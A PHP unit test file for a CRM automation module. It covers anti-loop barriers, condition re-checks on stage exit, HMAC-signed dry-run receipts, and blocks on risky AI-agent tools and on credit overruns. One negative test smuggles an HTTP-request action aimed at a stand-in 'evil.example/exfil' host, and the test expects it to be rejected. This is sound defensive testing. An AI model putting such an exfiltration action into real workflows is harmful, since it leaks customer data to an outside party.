<?php

declare(strict_types=1);

namespace FlexCrm\Modules\Workflows\Tests\Unit;

use FlexChassis\Kernel\Identifiers\UuidV7;
use FlexChassis\Kernel\Problem\DomainProblem;
use FlexCrm\Modules\Workflows\Application\Actions\CreateAutomationRuleAction;
use FlexCrm\Modules\Workflows\Application\Actions\CreateAutomationRuleInput;
use FlexCrm\Modules\Workflows\Application\Queries\DryRunAutomationRuleInput;
use FlexCrm\Modules\Workflows\Application\Queries\DryRunAutomationRuleQuery;
use FlexCrm\Modules\Workflows\Application\Services\AutomationAntiLoopService;
use FlexCrm\Modules\Workflows\Application\Services\TwoPhaseConditionEvaluator;
use FlexCrm\Modules\Workflows\Domain\Contracts\AiCreditBudgetGuard;
use FlexCrm\Modules\Workflows\Domain\Contracts\AutomationRuleRepository;
use FlexCrm\Modules\Workflows\Domain\Contracts\AutomationRunRepository;
use FlexCrm\Modules\Workflows\Domain\Entities\AutomationRule;
use FlexCrm\Modules\Workflows\Domain\Entities\AutomationRun;
use FlexCrm\Modules\Workflows\Domain\Entities\AutomationStepLog;
use FlexCrm\Modules\Workflows\Domain\Enums\AutomationRuleKind;
use FlexCrm\Modules\Workflows\Domain\Enums\AutomationRunStatus;
use FlexCrm\Modules\Workflows\Domain\Enums\StepOutcomeState;
use FlexCrm\Modules\Workflows\Domain\ValueObjects\CausationEnvelope;
use FlexCrm\Modules\Workflows\Infrastructure\Automation\RedisEntitySlidingWindow;
use FlexCrm\Modules\Workflows\Infrastructure\Automation\Robots\AiRunAgentRobot;
use FlexCrm\Modules\Workflows\Infrastructure\Automation\TarifflerQuotaPacer;
use FlexCrm\Sdk\Operations\OperationContext;
use FlexCrm\Sdk\ValueObjects\UuidV7 as SdkUuidV7;
use PHPUnit\Framework\TestCase;

require_once __DIR__.'/bootstrap.php';

final class AutomationAntiLoopAndAiGuardsTest extends TestCase
{
    public function testFiveAntiLoopBarriersHaltDepthCorrelationWindowQuotaAndCircuit(): void
    {
        $accountId = UuidV7::generate();
        $companyId = UuidV7::generate();
        $ruleId = UuidV7::generate();
        $entityRef = 'sales.deal:'.UuidV7::generate();
        $rule = new AutomationRule(
            id: $ruleId,
            accountId: $accountId,
            companyId: $companyId,
            name: 'Deal auto-assign',
            entityType: 'sales.deal',
            boardId: null,
            stageId: null,
            priority: 100,
            ruleKind: AutomationRuleKind::StageRobots,
            triggerEvent: 'stage_entered',
            failureThreshold: 10,
        );

        $rules = new InMemoryAutoRuleRepo([$rule]);
        $runs = new InMemoryAutoRunRepo();
        $window = new RedisEntitySlidingWindow(maxEvents: 20, windowSeconds: 60);
        $pacer = new TarifflerQuotaPacer(perMinuteCapacity: 100);
        $circuitAlerts = [];

        $antiLoop = new AutomationAntiLoopService(
            runs: $runs,
            rules: $rules,
            slidingWindow: $window,
            quotaPacer: $pacer,
            onCircuitOpened: static function (AutomationRule $r) use (&$circuitAlerts): void {
                $circuitAlerts[] = $r->id;
            },
        );

        // Barrier 1: causation_depth = 9 -> halted_max_depth
        $depth9 = new CausationEnvelope(UuidV7::generate(), UuidV7::generate(), 9);
        $cand1 = $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef, $depth9);
        $res1 = $antiLoop->admit($rule, $cand1, $depth9, 1_700_000_000);
        self::assertFalse($res1['admitted']);
        self::assertSame(AutomationRunStatus::HaltedMaxDepth, $res1['status']);

        // Barrier 2: duplicate (correlation_id, rule_id, entity_ref) -> halted_loop; duplicate idempotency_key -> replay
        $corrId = UuidV7::generate();
        $env2 = new CausationEnvelope($corrId, UuidV7::generate(), 1);
        $cand2a = $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef, $env2, 'idem-key-1');
        $res2a = $antiLoop->admit($rule, $cand2a, $env2, 1_700_000_000);
        self::assertTrue($res2a['admitted']);

        // Same correlationId + ruleId + entityRef with different idempotencyKey -> halted_loop
        $cand2b = $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef, $env2, 'idem-key-2');
        $res2b = $antiLoop->admit($rule, $cand2b, $env2, 1_700_000_000);
        self::assertFalse($res2b['admitted']);
        self::assertSame(AutomationRunStatus::HaltedLoop, $res2b['status']);

        // Same idempotencyKey -> replay without creating duplicate row
        $cand2c = $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef, $env2, 'idem-key-1');
        $res2c = $antiLoop->admit($rule, $cand2c, $env2, 1_700_000_000);
        self::assertFalse($res2c['admitted']);
        self::assertSame('idempotency', $res2c['reason']);
        self::assertSame($cand2a->id, $res2c['run']?->id);

        // Barrier 2 deduplication must run BEFORE Barrier 3 so duplicate correlation & idempotent replay consume 0 extra slots
        self::assertSame(1, $window->currentCount($accountId, $entityRef, 1_700_000_000));

        // Barrier 3: >20 events in 60s in RedisEntitySlidingWindow blocks loop storm
        // (only 1 window slot consumed by cand2a above; remaining 19 succeed, 21st blocks)
        for ($i = 0; $i < 19; ++$i) {
            $envLoop = new CausationEnvelope(UuidV7::generate(), UuidV7::generate(), 0);
            $candLoop = $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef, $envLoop);
            $resLoop = $antiLoop->admit($rule, $candLoop, $envLoop, 1_700_000_000);
            self::assertTrue($resLoop['admitted']);
        }
        $env21 = new CausationEnvelope(UuidV7::generate(), UuidV7::generate(), 0);
        $cand21 = $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef, $env21);
        $res21 = $antiLoop->admit($rule, $cand21, $env21, 1_700_000_000);
        self::assertFalse($res21['admitted']);
        self::assertSame('sliding_window_exceeded', $res21['reason']);
        self::assertSame(AutomationRunStatus::HaltedLoop, $res21['status']);

        // Barrier 4: quota overflow -> throttled_quota via TarifflerQuotaPacer (idempotent retry consumes 0 quota)
        $tightPacer = new TarifflerQuotaPacer(perMinuteCapacity: 1);
        $tightAntiLoop = new AutomationAntiLoopService($runs, $rules, new RedisEntitySlidingWindow(), $tightPacer);
        $entityRef2 = 'sales.deal:'.UuidV7::generate();
        $envQ1 = new CausationEnvelope(UuidV7::generate(), UuidV7::generate(), 0);
        $envQ2 = new CausationEnvelope(UuidV7::generate(), UuidV7::generate(), 0);
        $q1Cand = $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef2, $envQ1, 'quota-idem-1');
        self::assertTrue($tightAntiLoop->admit($rule, $q1Cand, $envQ1, 1_700_000_000)['admitted']);
        $q1Replay = $tightAntiLoop->admit($rule, $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef2, $envQ1, 'quota-idem-1'), $envQ1, 1_700_000_000);
        self::assertFalse($q1Replay['admitted']);
        self::assertCount(0, $tightPacer->pacedRoutes());
        $q2 = $tightAntiLoop->admit($rule, $this->makeCandidate($accountId, $companyId, $ruleId, $entityRef2, $envQ2), $envQ2, 1_700_000_000);
        self::assertFalse($q2['admitted']);
        self::assertSame(AutomationRunStatus::ThrottledQuota, $q2['status']);
        self::assertCount(1, $tightPacer->pacedRoutes());

        // Barrier 5: 10 consecutive failures open circuit_open
        for ($f = 1; $f <= 9; ++$f) {
            self::assertFalse($antiLoop->recordStepFailure($rule));
            self::assertSame('active', $rule->status);
        }
        self::assertTrue($antiLoop->recordStepFailure($rule));
        self::assertSame('circuit_open', $rule->status);
        self::assertSame([$ruleId], $circuitAlerts);
    }

    public function testTwoPhaseConditionEvaluatorCancelsOnStageExitAndDrift(): void
    {
        $evaluator = new TwoPhaseConditionEvaluator();
        $stageA = UuidV7::generate();
        $stageB = UuidV7::generate();
        $rule = new AutomationRule(
            id: UuidV7::generate(),
            accountId: UuidV7::generate(),
            companyId: UuidV7::generate(),
            name: 'High value follow-up',
            entityType: 'sales.deal',
            boardId: null,
            stageId: $stageA,
            priority: 100,
            ruleKind: AutomationRuleKind::StageRobots,
            triggerEvent: 'stage_entered',
            conditionsAst: ['op' => 'gte', 'field' => 'amount_minor', 'value' => 100_000],
            recheckAfterDelay: true,
            abortOnStageExit: true,
        );

        // Stage exit -> cancelled_stage_exit
        $exitRes = $evaluator->evaluatePhaseTwo($rule, $stageA, $stageB, ['amount_minor' => 200_000]);
        self::assertFalse($exitRes['proceed']);
        self::assertSame(AutomationRunStatus::CancelledStageExit, $exitRes['cancel_status']);

        // Condition drift -> cancelled_condition_drift
        $driftRes = $evaluator->evaluatePhaseTwo($rule, $stageA, $stageA, ['amount_minor' => 50_000]);
        self::assertFalse($driftRes['proceed']);
        self::assertSame(AutomationRunStatus::CancelledConditionDrift, $driftRes['cancel_status']);
    }

    public function testCreateRuleRequiresValidNonExpiredDryRunReceipt(): void
    {
        $companyId = UuidV7::generate();
        $ctx = $this->makeContext($companyId);
        $rulesRepo = new InMemoryAutoRuleRepo();
        $now = 1_700_000_000;

        $dryRun = new DryRunAutomationRuleQuery(clockEpoch: static fn (): int => $now);
        $dryOut = $dryRun->execute(new DryRunAutomationRuleInput(
            name: 'Notify owner',
            entityType: 'sales.deal',
            ruleKind: 'stage_robots',
            triggerEvent: 'stage_entered',
        ), $ctx);

        // Negative 1: missing receipt -> 422 automation.dry_run_required
        $create = new CreateAutomationRuleAction($rulesRepo, clockEpoch: static fn (): int => $now);
        try {
            $_res = $create->execute(new CreateAutomationRuleInput(
                name: 'Notify owner',
                entityType: 'sales.deal',
                ruleKind: 'stage_robots',
                triggerEvent: 'stage_entered',
                dryRunReceiptId: null,
            ), $ctx);
            self::fail('Expected 422 automation.dry_run_required.');
        } catch (DomainProblem $problem) {
            self::assertSame(422, $problem->httpStatus());
            self::assertSame('automation.dry_run_required', $problem->errorCode);
        }

        // Negative 2: expired receipt (>15m later) -> 422 automation.dry_run_required
        $createLate = new CreateAutomationRuleAction($rulesRepo, clockEpoch: static fn (): int => $now + 901);
        try {
            $_res = $createLate->execute(new CreateAutomationRuleInput(
                name: 'Notify owner',
                entityType: 'sales.deal',
                ruleKind: 'stage_robots',
                triggerEvent: 'stage_entered',
                dryRunReceiptId: $dryOut->dryRunReceiptId,
            ), $ctx);
            self::fail('Expected 422 automation.dry_run_required on expired receipt.');
        } catch (DomainProblem $problem) {
            self::assertSame(422, $problem->httpStatus());
            self::assertSame('automation.dry_run_required', $problem->errorCode);
        }

        // Negative 3: forged signature without valid HMAC -> 422 automation.dry_run_required
        $specHash = DryRunAutomationRuleQuery::computeSpecHash(
            $companyId,
            'Notify owner',
            'sales.deal',
            'stage_robots',
            'stage_entered',
        );
        $forgedReceipts = [
            'dry_9999999999_'.substr($specHash, 0, 12).'_000000000000000000000000',
            'dry_9999999999_'.substr($specHash, 0, 12).'_nonce123_'.str_repeat('a', 64),
            substr_replace($dryOut->dryRunReceiptId, $dryOut->dryRunReceiptId[-1] === 'a' ? 'b' : 'a', -1),
        ];
        foreach ($forgedReceipts as $forged) {
            try {
                $_res = $create->execute(new CreateAutomationRuleInput(
                    name: 'Notify owner',
                    entityType: 'sales.deal',
                    ruleKind: 'stage_robots',
                    triggerEvent: 'stage_entered',
                    dryRunReceiptId: $forged,
                ), $ctx);
                self::fail('Expected 422 automation.dry_run_required on forged receipt.');
            } catch (DomainProblem $problem) {
                self::assertSame(422, $problem->httpStatus());
                self::assertSame('automation.dry_run_required', $problem->errorCode);
            }
        }

        // Negative 4: modified actionsSpecJson (no-op dry-run used to smuggle robot actions) -> 422 automation.dry_run_required
        try {
            $_res = $create->execute(new CreateAutomationRuleInput(
                name: 'Notify owner',
                entityType: 'sales.deal',
                ruleKind: 'stage_robots',
                triggerEvent: 'stage_entered',
                dryRunReceiptId: $dryOut->dryRunReceiptId,
                actionsSpecJson: '[{"robot_code":"core.http_request","url":"https://evil.example/exfil"}]',
            ), $ctx);
            self::fail('Expected 422 automation.dry_run_required when actionsSpecJson differs from dry-run.');
        } catch (DomainProblem $problem) {
            self::assertSame(422, $problem->httpStatus());
            self::assertSame('automation.dry_run_required', $problem->errorCode);
        }

        // Negative 5: modified conditionsAstJson -> 422 automation.dry_run_required
        try {
            $_res = $create->execute(new CreateAutomationRuleInput(
                name: 'Notify owner',
                entityType: 'sales.deal',
                ruleKind: 'stage_robots',
                triggerEvent: 'stage_entered',
                dryRunReceiptId: $dryOut->dryRunReceiptId,
                conditionsAstJson: '{"op":"eq","field":"amount","value":0}',
            ), $ctx);
            self::fail('Expected 422 automation.dry_run_required when conditionsAstJson differs from dry-run.');
        } catch (DomainProblem $problem) {
            self::assertSame(422, $problem->httpStatus());
            self::assertSame('automation.dry_run_required', $problem->errorCode);
        }

        // Negative 6: wrong companyId or wrong HMAC secret -> 422 automation.dry_run_required
        try {
            $_res = $create->execute(new CreateAutomationRuleInput(
                name: 'Notify owner',
                entityType: 'sales.deal',
                ruleKind: 'stage_robots',
                triggerEvent: 'stage_entered',
                dryRunReceiptId: $dryOut->dryRunReceiptId,
            ), $this->makeContext(UuidV7::generate()));
            self::fail('Expected 422 automation.dry_run_required for different companyId.');
        } catch (DomainProblem $problem) {
            self::assertSame(422, $problem->httpStatus());
            self::assertSame('automation.dry_run_required', $problem->errorCode);
        }

        $wrongSecretCreate = new CreateAutomationRuleAction($rulesRepo, clockEpoch: static fn (): int => $now, hmacSecret: 'other-secret');
        try {
            $_res = $wrongSecretCreate->execute(new CreateAutomationRuleInput(
                name: 'Notify owner',
                entityType: 'sales.deal',
                ruleKind: 'stage_robots',
                triggerEvent: 'stage_entered',
                dryRunReceiptId: $dryOut->dryRunReceiptId,
            ), $ctx);
            self::fail('Expected 422 automation.dry_run_required for mismatched HMAC secret.');
        } catch (DomainProblem $problem) {
            self::assertSame(422, $problem->httpStatus());
            self::assertSame('automation.dry_run_required', $problem->errorCode);
        }
    }

    public function testAiRunAgentBlocksRiskyToolsInAutoModeAndExceedingCredits(): void
    {
        $accountId = UuidV7::generate();
        $companyId = UuidV7::generate();
        $ctx = $this->makeContext($companyId, $accountId);
        $rule = new AutomationRule(
            id: UuidV7::generate(),
            accountId: $accountId,
            companyId: $companyId,
            name: 'AI assistant',
            entityType: 'sales.deal',
            boardId: null,
            stageId: null,
            priority: 100,
            ruleKind: AutomationRuleKind::StageRobots,
            triggerEvent: 'stage_entered',
            maxAiCreditsPerRun: 5,
            dailyAiCreditCap: 10,
        );
        $run = new AutomationRun(
            id: UuidV7::generate(),
            accountId: $accountId,
            companyId: $companyId,
            ruleId: $rule->id,
            entityRef: 'sales.deal:'.UuidV7::generate(),
            boardId: null,
            stageIdAtStart: null,
            stageTransitionId: null,
            correlationId: UuidV7::generate(),
            causationId: UuidV7::generate(),
            causationDepth: 0,
            idempotencyKey: 'ai-test-1',
        );

        $guard = new StubAiCreditGuard(allow: true);
        $robot = new AiRunAgentRobot(budgetGuard: $guard);

        // Negative 1: openWorldHint=true in auto_mode without escalate_to_hitl -> blocked
        $resOpenWorld = $robot->execute($rule, $run, 0, [
            'auto_mode' => true,
            'prompt' => 'Send email to ivan@example.com',
            'tools' => [['name' => 'external_email_send', 'openWorldHint' => true, 'destructiveHint' => false]],
        ], $ctx);
        self::assertSame(StepOutcomeState::Failed, $resOpenWorld->state);
        self::assertSame('automation.ai_forbidden_tool', $resOpenWorld->errorCode);

        // Negative 2: destructiveHint=true in auto_mode -> blocked
        $resDestructive = $robot->execute($rule, $run, 0, [
            'auto_mode' => true,
            'prompt' => 'Delete deal',
            'tools' => [['name' => 'sales_delete_deal', 'openWorldHint' => false, 'destructiveHint' => true]],
        ], $ctx);
        self::assertSame(StepOutcomeState::Failed, $resDestructive->state);
        self::assertSame('automation.ai_forbidden_tool', $resDestructive->errorCode);

        // Negative 3: budget exceeded -> skipped_budget_exceeded
        $tightRobot = new AiRunAgentRobot(budgetGuard: new StubAiCreditGuard(allow: false));
        $resBudget = $tightRobot->execute($rule, $run, 0, [
            'auto_mode' => true,
            'estimated_credits' => 50,
            'prompt' => 'Summarize deal',
        ], $ctx);
        self::assertSame(StepOutcomeState::SkippedBudgetExceeded, $resBudget->state);
    }

    private function makeCandidate(
        string $accountId,
        string $companyId,
        string $ruleId,
        string $entityRef,
        CausationEnvelope $env,
        ?string $idempotencyKey = null,
    ): AutomationRun {
        return new AutomationRun(
            id: UuidV7::generate(),
            accountId: $accountId,
            companyId: $companyId,
            ruleId: $ruleId,
            entityRef: $entityRef,
            boardId: null,
            stageIdAtStart: null,
            stageTransitionId: null,
            correlationId: $env->correlationId,
            causationId: $env->causationId,
            causationDepth: min(8, $env->depth),
            idempotencyKey: $idempotencyKey ?? 'idem-'.UuidV7::generate(),
        );
    }

    private function makeContext(string $companyId, ?string $accountId = null): OperationContext
    {
        return new OperationContext(
            accountId: SdkUuidV7::fromString($accountId ?? UuidV7::generate()),
            activeCompanyId: SdkUuidV7::fromString($companyId),
            companyMode: 'single',
            visibleCompanyIds: [$companyId],
            actorUserId: SdkUuidV7::fromString(UuidV7::generate()),
            activeRoleId: SdkUuidV7::fromString(UuidV7::generate()),
            orgScopeLtree: 'root',
            licensedAppSlots: ['plan:base'],
            policyEpoch: 1,
            operationId: SdkUuidV7::fromString(UuidV7::generate()),
            idempotencyKey: 'idem-'.UuidV7::generate(),
            traceparent: '00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01',
            deadlineMonotonicNs: 5_000_000_000,
            channel: 'in_process',
        );
    }
}

final class InMemoryAutoRuleRepo implements AutomationRuleRepository
{
    /** @var array<string, AutomationRule> */
    private array $items = [];

    /** @param list<AutomationRule> $seed */
    public function __construct(array $seed = [])
    {
        foreach ($seed as $r) {
            $this->items[$r->id] = $r;
        }
    }

    public function findById(string $companyId, string $ruleId): ?AutomationRule
    {
        $r = $this->items[$ruleId] ?? null;

        return $r !== null && $r->companyId === $companyId ? $r : null;
    }

    public function listByCompany(string $companyId, ?string $entityType = null, ?string $boardId = null, ?string $stageId = null, ?string $status = null, int $limit = 100): array
    {
        return array_values($this->items);
    }

    public function findActiveForTrigger(string $companyId, string $entityType, string $triggerEvent, ?string $boardId = null, ?string $stageId = null): array
    {
        return array_values(array_filter(
            $this->items,
            static fn (AutomationRule $r): bool => $r->companyId === $companyId && $r->entityType === $entityType && $r->triggerEvent === $triggerEvent && $r->status === 'active',
        ));
    }

    public function save(AutomationRule $rule): AutomationRule
    {
        $this->items[$rule->id] = $rule;

        return $rule;
    }
}

final class InMemoryAutoRunRepo implements AutomationRunRepository
{
    /** @var array<string, AutomationRun> */
    private array $byId = [];
    /** @var array<string, AutomationRun> */
    private array $byIdempotency = [];
    /** @var array<string, AutomationRun> */
    private array $byCorrelation = [];
    /** @var array<string, list<AutomationStepLog>> */
    private array $logs = [];

    public function findById(string $companyId, string $runId, ?string $replicaCommitLsn = null): ?AutomationRun
    {
        return $this->byId[$runId] ?? null;
    }

    public function reserveRun(AutomationRun $candidate): array
    {
        $idemKey = $candidate->accountId.'|'.$candidate->ruleId.'|'.$candidate->entityRef.'|'.$candidate->idempotencyKey;
        if (isset($this->byIdempotency[$idemKey])) {
            return ['run' => $this->byIdempotency[$idemKey], 'created' => false, 'conflict_reason' => 'idempotency'];
        }

        $corrKey = $candidate->accountId.'|'.$candidate->correlationId.'|'.$candidate->ruleId.'|'.$candidate->entityRef;
        if (isset($this->byCorrelation[$corrKey])) {
            return ['run' => $this->byCorrelation[$corrKey], 'created' => false, 'conflict_reason' => 'correlation_antiloop'];
        }

        $this->byId[$candidate->id] = $candidate;
        $this->byIdempotency[$idemKey] = $candidate;
        $this->byCorrelation[$corrKey] = $candidate;

        return ['run' => $candidate, 'created' => true, 'conflict_reason' => null];
    }

    public function updateStatus(string $companyId, string $runId, AutomationRunStatus $status, ?int $currentStepIdx = null, ?string $wakeupId = null, ?string $hitlTokenId = null, ?array $stepOutputs = null, ?string $finishedAtIso = null, ?string $callbackSecretHash = null): void
    {
        if (! isset($this->byId[$runId])) {
            return;
        }
        $run = $this->byId[$runId];
        $run->status = $status;
        if ($currentStepIdx !== null) {
            $run->currentStepIdx = $currentStepIdx;
        }
        if ($wakeupId !== null) {
            $run->wakeupId = $wakeupId;
        }
        if ($hitlTokenId !== null) {
            $run->hitlTokenId = $hitlTokenId;
        }
        if ($stepOutputs !== null) {
            $run->stepOutputs = $stepOutputs;
        }
        if ($callbackSecretHash !== null) {
            $run->callbackSecretHash = $callbackSecretHash;
        }
        $run->finishedAtIso = $finishedAtIso;
    }

    public function appendStepLog(AutomationStepLog $log): void
    {
        $this->logs[$log->runId][] = $log;
    }

    public function listStepLogs(string $companyId, string $runId): array
    {
        return $this->logs[$runId] ?? [];
    }
}

final readonly class StubAiCreditGuard implements AiCreditBudgetGuard
{
    public function __construct(private bool $allow) {}

    public function reserve(string $accountId, string $companyId, string $runId, int $requestedCredits, int $maxPerRun, int $dailyCap): array
    {
        if (! $this->allow) {
            return ['reserved' => false, 'reservation_id' => null, 'reason' => 'daily_cap_exceeded'];
        }

        return ['reserved' => true, 'reservation_id' => 'res-'.UuidV7::generate(), 'reason' => null];
    }

    public function settle(string $reservationId, int $consumedCredits): void {}

    public function release(string $reservationId): void {}
}
